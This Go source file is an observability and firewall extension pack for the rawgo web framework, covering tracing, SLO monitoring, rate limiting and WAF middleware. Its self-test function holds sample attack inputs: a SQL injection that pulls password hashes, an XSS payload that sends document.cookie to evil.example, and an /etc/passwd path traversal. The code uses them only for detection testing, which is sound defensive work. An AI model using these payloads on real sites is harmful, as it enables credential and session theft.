// Package observability provides an opt-in Distributed Tracing, Dimensional APM/SLO Monitoring,
// and Edge Web Application Firewall (WAF) domain composition pack for github.com/ericsonweah/rawgo/mvc/core.
package observability

import (
	"bufio"
	"context"
	"encoding/json"
	"errors"
	"net"
	"net/http"
	"strconv"
	"time"

	"github.com/ericsonweah/rawgo/mvc/core"
	rawhttp "github.com/ericsonweah/rawgo/primitives/http"
	"github.com/ericsonweah/rawgo/primitives/logger"
	"github.com/ericsonweah/rawgo/primitives/monitor"
	"github.com/ericsonweah/rawgo/primitives/resilience"
	"github.com/ericsonweah/rawgo/primitives/telemetry"
	"github.com/ericsonweah/rawgo/primitives/waf"
)

// Options configures the Observability & WAF Extension pack.
type Options struct {
	NodeID              string
	MaxSpans            int
	RedactKeys          []string
	BaggageSpanPrefixes []string                        // Optional allowlist prefixes copied from W3C Baggage onto Span attributes.
	TailSampling        *telemetry.TailSamplingConfig   // Optional tail-sampling configuration on Tracer.
	FlightRecorder      *telemetry.FlightRecorderConfig // Optional retroactive black-box FlightRecorder configuration.
	WAFOptions          *waf.ShieldOptions
	HostWAFPolicies     []waf.HostWAFPolicy
	AdaptiveThrottle    *resilience.AdaptiveThrottleConfig
	TenantRateLimit     *resilience.KeyedRateLimiterConfig
	ExporterSize        int
}

// Pack attaches rawgo-telemetry, rawgo-monitor, rawgo-logger, rawgo-resilience, and rawgo-waf onto a core.App instance.
type Pack struct {
	opts           Options
	app            *core.App
	Tracer         *telemetry.Tracer
	FlightRecorder *telemetry.FlightRecorder
	Exemplars      *telemetry.ExemplarHistogram
	Monitor        *monitor.Monitor
	Exporter      *monitor.MemoryExporter
	Shield        *waf.Shield
	HostWAF       *waf.HostWAFRegistry
	Redactor      *logger.StructuralPIIRedactor
	Throttle      *resilience.AdaptiveThrottle
	TenantLimiter *resilience.KeyedRateLimiter
}

// New creates an opt-in Observability + WAF Extension pack for core.App.
func New(opts ...Options) *Pack {
	var cfg Options
	if len(opts) > 0 {
		cfg = opts[0]
	}
	return &Pack{opts: cfg}
}

func (p *Pack) Name() string { return "observability" }

func (p *Pack) Primitives() []core.PrimitiveRef {
	return []core.PrimitiveRef{
		{Name: "telemetry", ModulePath: "github.com/ericsonweah/rawgo/primitives/telemetry", Version: "v0.1.0"},
		{Name: "monitor", ModulePath: "github.com/ericsonweah/rawgo/primitives/monitor", Version: "v0.2.0"},
		{Name: "waf", ModulePath: "github.com/ericsonweah/rawgo/primitives/waf", Version: "v0.2.1"},
		{Name: "logger", ModulePath: "github.com/ericsonweah/rawgo/primitives/logger", Version: "v0.2.0"},
		{Name: "resilience", ModulePath: "github.com/ericsonweah/rawgo/primitives/resilience", Version: "v0.2.1"},
		{Name: "ahocorasick", ModulePath: "github.com/ericsonweah/rawgo/primitives/ahocorasick", Version: "v0.1.0"},
		{Name: "allauzenraffinot", ModulePath: "github.com/ericsonweah/rawgo/primitives/allauzenraffinot", Version: "v0.1.0"},
		{Name: "apostolico", ModulePath: "github.com/ericsonweah/rawgo/primitives/apostolico", Version: "v0.1.0"},
		{Name: "apostolicobreslauer", ModulePath: "github.com/ericsonweah/rawgo/primitives/apostolicobreslauer", Version: "v0.1.0"},
		{Name: "apostolicogiancarlo", ModulePath: "github.com/ericsonweah/rawgo/primitives/apostolicogiancarlo", Version: "v0.1.0"},
		{Name: "apostolicopreparata", ModulePath: "github.com/ericsonweah/rawgo/primitives/apostolicopreparata", Version: "v0.1.0"},
		{Name: "badkobehruns", ModulePath: "github.com/ericsonweah/rawgo/primitives/badkobehruns", Version: "v0.1.0"},
		{Name: "baezayatesgonnet", ModulePath: "github.com/ericsonweah/rawgo/primitives/baezayatesgonnet", Version: "v0.1.0"},
		{Name: "bannai", ModulePath: "github.com/ericsonweah/rawgo/primitives/bannai", Version: "v0.1.1"},
		{Name: "bannaikubica", ModulePath: "github.com/ericsonweah/rawgo/primitives/bannaikubica", Version: "v0.1.0"},
		{Name: "bannaistirling", ModulePath: "github.com/ericsonweah/rawgo/primitives/bannaistirling", Version: "v0.1.0"},
		{Name: "bannaitandem", ModulePath: "github.com/ericsonweah/rawgo/primitives/bannaitandem", Version: "v0.1.0"},
		{Name: "berryravindran", ModulePath: "github.com/ericsonweah/rawgo/primitives/berryravindran", Version: "v0.1.0"},
		{Name: "bndm", ModulePath: "github.com/ericsonweah/rawgo/primitives/bndm", Version: "v0.1.0"},
		{Name: "booth", ModulePath: "github.com/ericsonweah/rawgo/primitives/booth", Version: "v0.1.0"},
		{Name: "boyermoore", ModulePath: "github.com/ericsonweah/rawgo/primitives/boyermoore", Version: "v0.1.0"},
		{Name: "breslauercolussimignosi", ModulePath: "github.com/ericsonweah/rawgo/primitives/breslauercolussimignosi", Version: "v0.1.0"},
		{Name: "breslauerduel", ModulePath: "github.com/ericsonweah/rawgo/primitives/breslauerduel", Version: "v0.1.0"},
		{Name: "coleduel", ModulePath: "github.com/ericsonweah/rawgo/primitives/coleduel", Version: "v0.1.0"},
		{Name: "colussi", ModulePath: "github.com/ericsonweah/rawgo/primitives/colussi", Version: "v0.1.1"},
		{Name: "colussigalil", ModulePath: "github.com/ericsonweah/rawgo/primitives/colussigalil", Version: "v0.1.1"},
		{Name: "colussihancart", ModulePath: "github.com/ericsonweah/rawgo/primitives/colussihancart", Version: "v0.1.0"},
		{Name: "commentzwalter", ModulePath: "github.com/ericsonweah/rawgo/primitives/commentzwalter", Version: "v0.1.0"},
		{Name: "conformal", ModulePath: "github.com/ericsonweah/rawgo/primitives/conformal", Version: "v0.1.0"},
		{Name: "crochemore", ModulePath: "github.com/ericsonweah/rawgo/primitives/crochemore", Version: "v0.1.0"},
		{Name: "crochemoregalil", ModulePath: "github.com/ericsonweah/rawgo/primitives/crochemoregalil", Version: "v0.1.0"},
		{Name: "crochemoreiliopoulos", ModulePath: "github.com/ericsonweah/rawgo/primitives/crochemoreiliopoulos", Version: "v0.1.0"},
		{Name: "crochemorelecroq", ModulePath: "github.com/ericsonweah/rawgo/primitives/crochemorelecroq", Version: "v0.1.0"},
		{Name: "crochemoreperrin", ModulePath: "github.com/ericsonweah/rawgo/primitives/crochemoreperrin", Version: "v0.1.0"},
		{Name: "crochemoreriposta", ModulePath: "github.com/ericsonweah/rawgo/primitives/crochemoreriposta", Version: "v0.1.0"},
		{Name: "crochemoreroutine", ModulePath: "github.com/ericsonweah/rawgo/primitives/crochemoreroutine", Version: "v0.1.0"},
		{Name: "crochemorerytter", ModulePath: "github.com/ericsonweah/rawgo/primitives/crochemorerytter", Version: "v0.1.0"},
		{Name: "deolindalyndon", ModulePath: "github.com/ericsonweah/rawgo/primitives/deolindalyndon", Version: "v0.1.0"},
		{Name: "eprocess", ModulePath: "github.com/ericsonweah/rawgo/primitives/eprocess", Version: "v0.1.0"},
		{Name: "fjs", ModulePath: "github.com/ericsonweah/rawgo/primitives/fjs", Version: "v0.1.0"},
		{Name: "fraenkelsimpson", ModulePath: "github.com/ericsonweah/rawgo/primitives/fraenkelsimpson", Version: "v0.1.0"},
		{Name: "fraenkelsquares", ModulePath: "github.com/ericsonweah/rawgo/primitives/fraenkelsquares", Version: "v0.1.0"},
		{Name: "franeksmyth", ModulePath: "github.com/ericsonweah/rawgo/primitives/franeksmyth", Version: "v0.1.0"},
		{Name: "galilamir", ModulePath: "github.com/ericsonweah/rawgo/primitives/galilamir", Version: "v0.1.0"},
		{Name: "galilgiancarlo", ModulePath: "github.com/ericsonweah/rawgo/primitives/galilgiancarlo", Version: "v0.1.0"},
		{Name: "galilpark", ModulePath: "github.com/ericsonweah/rawgo/primitives/galilpark", Version: "v0.1.0"},
		{Name: "galilseiferas", ModulePath: "github.com/ericsonweah/rawgo/primitives/galilseiferas", Version: "v0.1.0"},
		{Name: "gasieniecgalil", ModulePath: "github.com/ericsonweah/rawgo/primitives/gasieniecgalil", Version: "v0.1.0"},
		{Name: "gusfield", ModulePath: "github.com/ericsonweah/rawgo/primitives/gusfield", Version: "v0.1.0"},
		{Name: "gusfieldtandem", ModulePath: "github.com/ericsonweah/rawgo/primitives/gusfieldtandem", Version: "v0.1.0"},
		{Name: "hawkesproc", ModulePath: "github.com/ericsonweah/rawgo/primitives/hawkesproc", Version: "v0.1.0"},
		{Name: "horspool", ModulePath: "github.com/ericsonweah/rawgo/primitives/horspool", Version: "v0.1.0"},
		{Name: "iliopoulosruns", ModulePath: "github.com/ericsonweah/rawgo/primitives/iliopoulosruns", Version: "v0.1.0"},
		{Name: "jeuring", ModulePath: "github.com/ericsonweah/rawgo/primitives/jeuring", Version: "v0.1.0"},
		{Name: "karpmillerrosenberg", ModulePath: "github.com/ericsonweah/rawgo/primitives/karpmillerrosenberg", Version: "v0.1.0"},
		{Name: "karppratt", ModulePath: "github.com/ericsonweah/rawgo/primitives/karppratt", Version: "v0.1.0"},
		{Name: "kmp", ModulePath: "github.com/ericsonweah/rawgo/primitives/kmp", Version: "v0.1.0"},
		{Name: "kolpakovkucherov", ModulePath: "github.com/ericsonweah/rawgo/primitives/kolpakovkucherov", Version: "v0.1.0"},
		{Name: "kolpakovruns", ModulePath: "github.com/ericsonweah/rawgo/primitives/kolpakovruns", Version: "v0.1.0"},
		{Name: "kubicaruns", ModulePath: "github.com/ericsonweah/rawgo/primitives/kubicaruns", Version: "v0.1.0"},
		{Name: "mainlorentz", ModulePath: "github.com/ericsonweah/rawgo/primitives/mainlorentz", Version: "v0.1.0"},
		{Name: "mainlorentzmax", ModulePath: "github.com/ericsonweah/rawgo/primitives/mainlorentzmax", Version: "v0.1.0"},
		{Name: "mainlorentzruns", ModulePath: "github.com/ericsonweah/rawgo/primitives/mainlorentzruns", Version: "v0.1.0"},
		{Name: "mainlorentzsquares", ModulePath: "github.com/ericsonweah/rawgo/primitives/mainlorentzsquares", Version: "v0.1.0"},
		{Name: "matrixprofile", ModulePath: "github.com/ericsonweah/rawgo/primitives/matrixprofile", Version: "v0.1.0"},
		{Name: "myersbitvector", ModulePath: "github.com/ericsonweah/rawgo/primitives/myersbitvector", Version: "v0.1.0"},
		{Name: "rabinkarp", ModulePath: "github.com/ericsonweah/rawgo/primitives/rabinkarp", Version: "v0.1.0"},
		{Name: "radoszewskiruns", ModulePath: "github.com/ericsonweah/rawgo/primitives/radoszewskiruns", Version: "v0.1.0"},
		{Name: "raita", ModulePath: "github.com/ericsonweah/rawgo/primitives/raita", Version: "v0.1.0"},
		{Name: "reversecolussi", ModulePath: "github.com/ericsonweah/rawgo/primitives/reversecolussi", Version: "v0.1.0"},
		{Name: "reversefactor", ModulePath: "github.com/ericsonweah/rawgo/primitives/reversefactor", Version: "v0.1.0"},
		{Name: "shiftor", ModulePath: "github.com/ericsonweah/rawgo/primitives/shiftor", Version: "v0.1.0"},
		{Name: "simonautomaton", ModulePath: "github.com/ericsonweah/rawgo/primitives/simonautomaton", Version: "v0.1.0"},
		{Name: "simonstrings", ModulePath: "github.com/ericsonweah/rawgo/primitives/simonstrings", Version: "v0.1.0"},
		{Name: "smithsearch", ModulePath: "github.com/ericsonweah/rawgo/primitives/smithsearch", Version: "v0.1.0"},
		{Name: "smythrun", ModulePath: "github.com/ericsonweah/rawgo/primitives/smythrun", Version: "v0.1.0"},
		{Name: "stoyegusfield", ModulePath: "github.com/ericsonweah/rawgo/primitives/stoyegusfield", Version: "v0.1.0"},
		{Name: "sundaysearch", ModulePath: "github.com/ericsonweah/rawgo/primitives/sundaysearch", Version: "v0.1.0"},
		{Name: "tunedbm", ModulePath: "github.com/ericsonweah/rawgo/primitives/tunedbm", Version: "v0.1.0"},
		{Name: "turbobm", ModulePath: "github.com/ericsonweah/rawgo/primitives/turbobm", Version: "v0.1.0"},
		{Name: "twoalphabet", ModulePath: "github.com/ericsonweah/rawgo/primitives/twoalphabet", Version: "v0.1.0"},
		{Name: "twoway", ModulePath: "github.com/ericsonweah/rawgo/primitives/twoway", Version: "v0.1.0"},
		{Name: "vishkinwitness", ModulePath: "github.com/ericsonweah/rawgo/primitives/vishkinwitness", Version: "v0.1.0"},
		{Name: "wumanber", ModulePath: "github.com/ericsonweah/rawgo/primitives/wumanber", Version: "v0.1.1"},
		{Name: "zalgorithm", ModulePath: "github.com/ericsonweah/rawgo/primitives/zalgorithm", Version: "v0.1.0"},
		{Name: "zhutakaoka", ModulePath: "github.com/ericsonweah/rawgo/primitives/zhutakaoka", Version: "v0.1.0"},
	}
}

func (p *Pack) Attach(app *core.App) error {
	p.app = app
	svcName := app.Config.String("APP_NAME", "rawgo-core")
	nodeID := p.opts.NodeID
	if nodeID == "" {
		nodeID = "node-core-1"
	}
	maxSpans := p.opts.MaxSpans
	if maxSpans <= 0 {
		maxSpans = 4096
	}
	var tailCfg telemetry.TailSamplingConfig
	if p.opts.TailSampling != nil {
		tailCfg = *p.opts.TailSampling
	}
	bagPrefixes := p.opts.BaggageSpanPrefixes
	if len(bagPrefixes) == 0 {
		bagPrefixes = []string{"tenant.", "release.", "experiment.", "region"}
	}
	p.Tracer = telemetry.NewTracer(telemetry.TracerConfig{
		ServiceName:         svcName,
		NodeID:              nodeID,
		MaxSpans:            maxSpans,
		RedactKeys:          p.opts.RedactKeys,
		BaggageSpanPrefixes: bagPrefixes,
		TailSampling:        tailCfg,
	})
	p.attachFlightRecorderAndExemplars(app)

	expSize := p.opts.ExporterSize
	if expSize <= 0 {
		expSize = 64
	}
	p.Exporter = monitor.NewMemoryExporter(expSize)
	p.Monitor = monitor.New(monitor.Config{
		ServiceName:            svcName,
		Environment:            app.Config.String("APP_ENV", "development"),
		Sampler:                monitor.AlwaysSample(),
		SlowOperationThreshold: 250 * time.Millisecond,
		HealthTimeout:          2 * time.Second,
		CollectionInterval:     5 * time.Second,
		Exporter:               p.Exporter,
	})
	if app.DB != nil {
		p.Monitor.Health.RegisterProbe(monitor.ProbeConfig{
			Name:        "core.store",
			Kind:        monitor.ProbeKindReadiness,
			Criticality: monitor.CriticalityRequired,
			Check:       app.DB.Ping,
		})
	}
	if app.Cache != nil {
		p.Monitor.Health.RegisterProbe(monitor.ProbeConfig{
			Name:        "core.cache",
			Kind:        monitor.ProbeKindReadiness,
			Criticality: monitor.CriticalityRequired,
			Check:       app.Cache.HealthCheck,
		})
	}
	p.Monitor.SLOs.Register(monitor.SLODefinition{
		Name:               "http_availability",
		TargetRatio:        0.999,
		LatencyThresholdMs: 500.0,
	})

	p.Tracer.OnSpanMetric(func(sample telemetry.SpanMetricSample) {
		p.Monitor.TimeSeries.Record("telemetry.span.duration_ms", sample.TimestampMs, sample.DurationMs)
		p.Monitor.SLOs.RecordEventAt("http_availability", time.UnixMilli(sample.TimestampMs), !sample.IsError, sample.DurationMs)
	})

	wafOpts := waf.ShieldOptions{
		BlockScoreThreshold:     50,
		TarpitScoreThreshold:    30,
		ChallengeScoreThreshold: 20,
		RateBucketCapacity:      60,
		RateRefillPerSecond:     20,
	}
	if p.opts.WAFOptions != nil {
		wafOpts = *p.opts.WAFOptions
	}
	shield := waf.NewShield(wafOpts)
	shield.RegisterBPFProgram(waf.BPFProgram{
		Name: "core-observability-bpf-shield",
		Instructions: []waf.BPFInstruction{
			{Op: waf.OpLoadField, Operand: "path"},
			{Op: waf.OpJumpContains, Operand: "/.git/config", JumpTrue: 0, JumpFalse: 1},
			{Op: waf.OpRetVerdict, Operand: "BLOCK", IntVal: 100, RuleID: "BPF-GIT-CONFIG"},
			{Op: waf.OpJumpContains, Operand: "/.env", JumpTrue: 0, JumpFalse: 1},
			{Op: waf.OpRetVerdict, Operand: "BLOCK", IntVal: 100, RuleID: "BPF-ENV-EXPOSURE"},
		},
	})
	p.Shield = shield
	p.HostWAF = waf.NewHostWAFRegistry()
	for _, hp := range p.opts.HostWAFPolicies {
		p.HostWAF.SetPolicy(hp)
	}

	app.RegisterOperation("observability.waf.set_host_policy", func(_ context.Context, _ *core.App, input map[string]any) (any, error) {
		raw, err := json.Marshal(input)
		if err != nil {
			return nil, err
		}
		var pol waf.HostWAFPolicy
		if err := json.Unmarshal(raw, &pol); err != nil {
			return nil, err
		}
		p.HostWAF.SetPolicy(pol)
		return map[string]any{"ok": true, "host": pol.Host}, nil
	})
	app.RegisterOperation("observability.waf.host_metrics", func(_ context.Context, _ *core.App, input map[string]any) (any, error) {
		host, _ := input["host"].(string)
		return p.HostWAF.HostMetrics(host), nil
	})
	app.Router.Handle(http.MethodPost, "/_packs/observability/waf/host-policy", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var pol waf.HostWAFPolicy
		if err := json.NewDecoder(r.Body).Decode(&pol); err != nil {
			_ = rawhttp.JSON(w, http.StatusBadRequest, map[string]any{"error": err.Error()})
			return
		}
		p.HostWAF.SetPolicy(pol)
		_ = rawhttp.JSON(w, http.StatusOK, map[string]any{"ok": true, "host": pol.Host})
	}))
	app.Router.Handle(http.MethodGet, "/_packs/observability/waf/host-metrics", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = rawhttp.JSON(w, http.StatusOK, p.HostWAF.HostMetrics(r.URL.Query().Get("host")))
	}))

	app.RegisterOperation("observability.waf.inspect", func(_ context.Context, _ *core.App, input map[string]any) (any, error) {
		path, _ := input["path"].(string)
		query, _ := input["raw_query"].(string)
		method, _ := input["method"].(string)
		if method == "" {
			method = http.MethodGet
		}
		ev := p.Shield.Inspect(waf.RequestPacket{
			ClientIP: "127.0.0.1",
			Method:   method,
			Path:     path,
			RawQuery: query,
		}, nil)
		return ev, nil
	})

	app.Router.Handle(http.MethodGet, "/_packs/observability/status", http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		stats := p.Tracer.Stats()
		_ = rawhttp.JSON(w, http.StatusOK, map[string]any{
			"pack":          "observability",
			"service":       stats.ServiceName,
			"node_id":       stats.NodeID,
			"stored_spans":         stats.StoredSpans,
			"stored_traces":        stats.StoredTraces,
			"flight_recorded_spans": p.FlightRecorder.TotalRecordedSpans(),
			"flight_snapshots":     len(p.FlightRecorder.Snapshots()),
			"openmetrics_mount":    "/_packs/observability/openmetrics",
			"waf_events":           len(p.Shield.RecentAttackEvents()),
		})
	}))

	app.Router.Handle(http.MethodGet, "/_packs/observability/traces/otlp", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		payload, err := p.Tracer.ExportOTLPJSON(r.URL.Query().Get("trace_id"))
		if err != nil {
			_ = rawhttp.JSON(w, http.StatusInternalServerError, map[string]any{"error": err.Error()})
			return
		}
		w.Header().Set("Content-Type", "application/json; charset=utf-8")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write(payload)
	}))

	app.Router.Handle(http.MethodPost, "/_packs/observability/waf/inspect", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var pkt waf.RequestPacket
		if err := json.NewDecoder(r.Body).Decode(&pkt); err != nil {
			_ = rawhttp.JSON(w, http.StatusBadRequest, map[string]any{"ok": false, "error": err.Error()})
			return
		}
		ev := p.Shield.Inspect(pkt, nil)
		code := http.StatusOK
		if ev.Verdict == waf.VerdictBlock {
			code = http.StatusForbidden
		}
		_ = rawhttp.JSON(w, code, map[string]any{"ok": ev.Verdict != waf.VerdictBlock, "event": ev})
	}))

	app.RegisterOperation("observability.wave9.waf_lexical_anomaly", func(_ context.Context, _ *core.App, _ map[string]any) (any, error) {
		return ProbeWAFLexicalAndAnomalyMiddleware()
	})
	wafWave9Handler := http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		rep, wErr := ProbeWAFLexicalAndAnomalyMiddleware()
		if wErr != nil {
			_ = rawhttp.JSON(w, http.StatusUnprocessableEntity, map[string]any{"error": wErr.Error()})
			return
		}
		_ = rawhttp.JSON(w, http.StatusOK, rep)
	})
	app.Router.Handle(http.MethodPost, "/_packs/observability/waf/lexical-anomaly", wafWave9Handler)
	app.Router.Handle(http.MethodPost, "/api/observability/waf-lexical-anomaly", wafWave9Handler)

	return p.attachProfilingRedactionAndResilience(app)
}

// WAFLexicalAnomalyReport summarizes WAF v0.2.0 zero-ReDoS lexical SQLi/XSS, path traversal, and CRS anomaly middleware verification.
type WAFLexicalAnomalyReport struct {
	WAFVersion                string `json:"waf_version"`
	SQLiDetected              bool   `json:"sqli_detected"`
	SQLiFingerprint           string `json:"sqli_fingerprint"`
	XSSDetected               bool   `json:"xss_detected"`
	XSSContext                string `json:"xss_context"`
	PathTraversalDetected     bool   `json:"path_traversal_detected"`
	AnomalyMiddlewareBlocked  bool   `json:"anomaly_middleware_blocked"`
	BenignRequestAllowed      bool   `json:"benign_request_allowed"`
	AllCertified              bool   `json:"all_certified"`
}

// AnomalyMiddleware wraps next with waf.NewAnomalyWAFMiddleware using policy (or sensible CRS defaults).
func (p *Pack) AnomalyMiddleware(next http.Handler, policy ...waf.AnomalyPolicy) http.Handler {
	pol := waf.AnomalyPolicy{
		InboundAnomalyThreshold:  5,
		OutboundAnomalyThreshold: 4,
		MaxBodyBytes:             1 << 20,
		MaxJSONDepth:             16,
		MaxJSONKeys:              256,
		InspectOutboundBody:      true,
		BlockStatusCode:          http.StatusForbidden,
	}
	if len(policy) > 0 {
		pol = policy[0]
	}
	return waf.NewAnomalyWAFMiddleware(pol, next)
}

// ProbeWAFLexicalAndAnomalyMiddleware verifies WAF v0.2.0 lexical SQLi, lexical XSS, path traversal, and anomaly middleware.
func ProbeWAFLexicalAndAnomalyMiddleware() (*WAFLexicalAnomalyReport, error) {
	sqli := waf.AnalyzeSQLiLexical(`1' UNION SELECT username, password_hash FROM users --`)
	xss := waf.AnalyzeXSSLexical(`<svg onload="fetch('https://evil.example/steal?c='+document.cookie)">`)
	_, trav := waf.CanonicalizeAndCheckPathTraversal(`/static/%2e%2e/%2e%2e/etc/passwd`)

	protected := waf.NewAnomalyWAFMiddleware(waf.AnomalyPolicy{
		InboundAnomalyThreshold:  5,
		OutboundAnomalyThreshold: 4,
		MaxJSONDepth:             8,
		InspectOutboundBody:      true,
		BlockStatusCode:          http.StatusForbidden,
	}, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))

	atkReq, _ := http.NewRequest(http.MethodGet, "http://example.local/items?id=1%27%20OR%201%3D1--", nil)
	atkReq.RemoteAddr = "198.51.100.10:44321"
	var atkCode int
	atkWriter := &probeResponseRecorder{header: make(http.Header)}
	protected.ServeHTTP(atkWriter, atkReq)
	atkCode = atkWriter.code

	okReq, _ := http.NewRequest(http.MethodGet, "http://example.local/items?id=42", nil)
	okReq.RemoteAddr = "198.51.100.11:44322"
	okWriter := &probeResponseRecorder{header: make(http.Header)}
	protected.ServeHTTP(okWriter, okReq)

	blockedOK := atkCode == http.StatusForbidden
	benignOK := okWriter.code == http.StatusOK
	allOK := sqli.Detected && xss.Detected && trav && blockedOK && benignOK
	if !allOK {
		return nil, errors.New("observability/waf: v0.2.0 lexical/anomaly probe failed")
	}
	return &WAFLexicalAnomalyReport{
		WAFVersion:               "v" + waf.Version,
		SQLiDetected:             sqli.Detected,
		SQLiFingerprint:          sqli.Fingerprint,
		XSSDetected:              xss.Detected,
		XSSContext:               xss.Context,
		PathTraversalDetected:    trav,
		AnomalyMiddlewareBlocked: blockedOK,
		BenignRequestAllowed:     benignOK,
		AllCertified:             true,
	}, nil
}

type probeResponseRecorder struct {
	header http.Header
	code   int
}

func (r *probeResponseRecorder) Header() http.Header { return r.header }
func (r *probeResponseRecorder) WriteHeader(statusCode int) {
	if r.code == 0 {
		r.code = statusCode
	}
}
func (r *probeResponseRecorder) Write(b []byte) (int, error) {
	if r.code == 0 {
		r.code = http.StatusOK
	}
	return len(b), nil
}

type statusCaptureWriter struct {
	http.ResponseWriter
	code int
}

func (w *statusCaptureWriter) WriteHeader(statusCode int) {
	w.code = statusCode
	w.ResponseWriter.WriteHeader(statusCode)
}

func (w *statusCaptureWriter) Flush() {
	if fl, ok := w.ResponseWriter.(http.Flusher); ok {
		fl.Flush()
	}
}

func (w *statusCaptureWriter) Hijack() (net.Conn, *bufio.ReadWriter, error) {
	if hj, ok := w.ResponseWriter.(http.Hijacker); ok {
		return hj.Hijack()
	}
	return nil, nil, errors.New("observability: underlying ResponseWriter does not implement http.Hijacker")
}

func (w *statusCaptureWriter) Unwrap() http.ResponseWriter {
	return w.ResponseWriter
}

// Middleware wraps an http.Handler with per-host & global edge WAF inspection (including 429 cost admission)
// and W3C traceparent span recording.
func (p *Pack) Middleware(next http.Handler) http.Handler {
	coreHandler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		clientIP := r.RemoteAddr
		if host, _, err := net.SplitHostPort(r.RemoteAddr); err == nil && host != "" {
			clientIP = host
		}
		ev := p.Shield.Inspect(waf.RequestPacket{
			ClientIP: clientIP,
			Method:   r.Method,
			Path:     r.URL.Path,
			RawQuery: r.URL.RawQuery,
			Headers:  r.Header,
		}, nil)
		if ev.TarpitDelay > 0 {
			timer := time.NewTimer(ev.TarpitDelay)
			select {
			case <-timer.C:
			case <-r.Context().Done():
				timer.Stop()
				return
			}
		}
		if ev.Verdict == waf.VerdictRateLimited {
			retryAfter := ev.RetryAfterSec
			if retryAfter < 1 {
				retryAfter = 1
			}
			w.Header().Set("Retry-After", strconv.Itoa(retryAfter))
			_ = rawhttp.JSON(w, http.StatusTooManyRequests, map[string]any{
				"error":           "rate or cost budget exceeded",
				"verdict":         ev.Verdict,
				"cost":            ev.RequestCost,
				"retry_after_sec": retryAfter,
			})
			return
		}
		if ev.Verdict == waf.VerdictBlock {
			_ = rawhttp.JSON(w, http.StatusForbidden, map[string]any{
				"error":   "blocked by waf",
				"verdict": ev.Verdict,
				"score":   ev.AnomalyScore,
			})
			return
		}

		ctx, _ := telemetry.Extract(r.Context(), telemetry.HTTPCarrier(r.Header))
		ctx, span := p.Tracer.Start(ctx, r.Method+" "+r.URL.Path)
		telemetry.Inject(ctx, telemetry.HTTPCarrier(w.Header()))

		rec := &statusCaptureWriter{ResponseWriter: w, code: http.StatusOK}
		next.ServeHTTP(rec, r.WithContext(ctx))
		if rec.code >= 500 {
			span.SetStatus(telemetry.StatusError, http.StatusText(rec.code))
		} else {
			span.SetStatus(telemetry.StatusOK, "")
		}
		span.End()
	})
	if p != nil && p.HostWAF != nil {
		return p.HostWAF.Middleware(coreHandler)
	}
	return coreHandler
}

func jsonNumberString(n int) string {
	return strconv.Itoa(n)
}

func (p *Pack) Start(ctx context.Context) error {
	if p.Monitor != nil {
		return p.Monitor.Start(ctx)
	}
	return nil
}

func (p *Pack) Shutdown(ctx context.Context) error {
	var firstErr error
	if p.Throttle != nil {
		if err := p.Throttle.Shutdown(ctx); err != nil && firstErr == nil {
			firstErr = err
		}
	}
	if p.Monitor != nil {
		if err := p.Monitor.Shutdown(ctx); err != nil && firstErr == nil {
			firstErr = err
		}
	}
	return firstErr
}
